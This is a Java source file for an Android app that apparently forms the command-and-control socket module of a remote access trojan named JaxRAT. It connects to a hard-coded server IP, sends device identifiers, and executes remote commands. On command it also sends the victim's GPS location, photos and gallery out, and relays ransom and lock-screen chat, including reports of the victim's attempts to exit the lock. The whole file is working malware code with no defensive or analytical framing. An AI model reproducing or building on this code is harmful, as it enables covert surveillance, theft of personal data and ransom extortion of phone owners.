package com.ezax.agent;

import android.app.ActivityManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.BatteryManager;
import android.os.Build;
import android.provider.Settings;
import android.util.Log;

import org.json.JSONObject;

import java.net.URISyntaxException;
import java.util.Locale;

import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;

public class SocketManager {
    private static Socket mSocket;
    private static final String SERVER_URL = "http://100.123.138.16:5000";
    private static boolean v4ListenersAttached = false;

    public static void connect(final JaxRATService service) {
        try {
            mSocket = IO.socket(SERVER_URL);

            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override public void call(Object... args) {
                    try {
                        JSONObject deviceInfo = new JSONObject();
                        String androidId = Settings.Secure.getString(service.getContentResolver(), Settings.Secure.ANDROID_ID);
                        if (androidId == null || androidId.isEmpty()) androidId = "unknown";
                        deviceInfo.put("device_id", "HP-" + androidId.substring(0, Math.min(androidId.length(), 8)));
                        deviceInfo.put("device_name", Build.MANUFACTURER + " " + Build.MODEL);
                        deviceInfo.put("android_version", Build.VERSION.RELEASE);
                        deviceInfo.put("country", Locale.getDefault().getCountry());

                        IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
                        Intent batteryStatus;
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                            batteryStatus = service.registerReceiver(null, ifilter, Context.RECEIVER_NOT_EXPORTED);
                        } else {
                            batteryStatus = service.registerReceiver(null, ifilter);
                        }
                        int level = batteryStatus != null ? batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) : 0;
                        deviceInfo.put("battery", level);
                        long totalRam = getTotalRAM(service);
                        deviceInfo.put("ram", totalRam + "GB");

                        Log.d("JXR_SOCKET", "device_connect payload: " + deviceInfo.toString());
                        mSocket.emit("device_connect", deviceInfo);
                    } catch (Exception e) {
                        Log.e("JXR_SOCKET", "device_connect error", e);
                    }
                }
            });

            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override public void call(Object... args) {
                    if (args.length > 0 && args[0] != null) {
                        service.executeCommand(args[0].toString());
                    }
                }
            });

            mSocket.on("minta_lokasi_target_dari_web", new Emitter.Listener() {
                @Override public void call(Object... args) {
                    service.ambilLokasiUntukV5();
                }
            });

            mSocket.on("terima_ransom_chat", new Emitter.Listener() {
                @Override public void call(Object... args) {
                    if (args.length > 0 && args[0] != null) {
                        try {
                            JSONObject data = (args[0] instanceof JSONObject)
                                    ? (JSONObject) args[0]
                                    : new JSONObject(args[0].toString());
                            if (RansomChatActivity.instance != null) {
                                RansomChatActivity.instance.onIncomingChat(data);
                            }
                        } catch (Exception e) { Log.e("JXR_SOCKET", "terima_ransom_chat err", e); }
                    }
                }
            });

            v4ListenersAttached = false;
            mSocket.connect();
            ensureV4Listeners();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    public static void ensureV4Listeners() {
        if (mSocket == null) return;
        if (v4ListenersAttached) return;

        mSocket.on("terima_chat_v4", new Emitter.Listener() {
            @Override public void call(Object... args) {
                if (args.length > 0 && args[0] != null) {
                    try {
                        JSONObject data = (args[0] instanceof JSONObject)
                                ? (JSONObject) args[0]
                                : new JSONObject(args[0].toString());
                        if (ChatLockV4Activity.instance != null) {
                            ChatLockV4Activity.instance.onIncomingChat(data);
                        }
                    } catch (Exception e) { Log.e("JXR_SOCKET", "terima_chat_v4 err", e); }
                }
            }
        });

        mSocket.on("terima_chat_v4_control", new Emitter.Listener() {
            @Override public void call(Object... args) {
                if (args.length > 0 && args[0] != null) {
                    try {
                        JSONObject data = (args[0] instanceof JSONObject)
                                ? (JSONObject) args[0]
                                : new JSONObject(args[0].toString());
                        if (ChatLockV4Activity.instance != null) {
                            ChatLockV4Activity.instance.onIncomingControl(data);
                        }
                    } catch (Exception e) { Log.e("JXR_SOCKET", "terima_chat_v4_control err", e); }
                }
            }
        });

        v4ListenersAttached = true;
    }

    private static long getTotalRAM(Context context) {
        ActivityManager actManager = (ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
        ActivityManager.MemoryInfo memInfo = new ActivityManager.MemoryInfo();
        actManager.getMemoryInfo(memInfo);
        return memInfo.totalMem / (1024 * 1024 * 1024);
    }

    public static void emitGps(JSONObject gpsData) {
        if (mSocket != null) mSocket.emit("kirim_gps_ke_web", gpsData);
    }
    public static void emitFoto(JSONObject fotoData) {
        if (mSocket != null) mSocket.emit("kirim_foto_ke_web", fotoData);
    }
    public static void emitGaleri(JSONObject galeriData) {
        if (mSocket != null) mSocket.emit("kirim_galeri_ke_web", galeriData);
    }
    public static void emitLockEvent(String eventName, JSONObject data) {
        if (mSocket != null) mSocket.emit(eventName, data);
    }
    public static void emitChatV4KeWeb(JSONObject data) {
        if (mSocket != null) mSocket.emit("kirim_chat_v4_ke_web", data);
    }
    public static void emitV4ExitAttempt(JSONObject data) {
        if (mSocket != null) mSocket.emit("kirim_v4_exit_attempt_ke_web", data);
    }
    public static void emitRansomChatKeWeb(JSONObject data) {
        if (mSocket != null) mSocket.emit("kirim_ransom_chat_ke_web", data);
    }

    public static void disconnect() {
        if (mSocket != null) { mSocket.disconnect(); mSocket.off(); }
        v4ListenersAttached = false;
    }
}
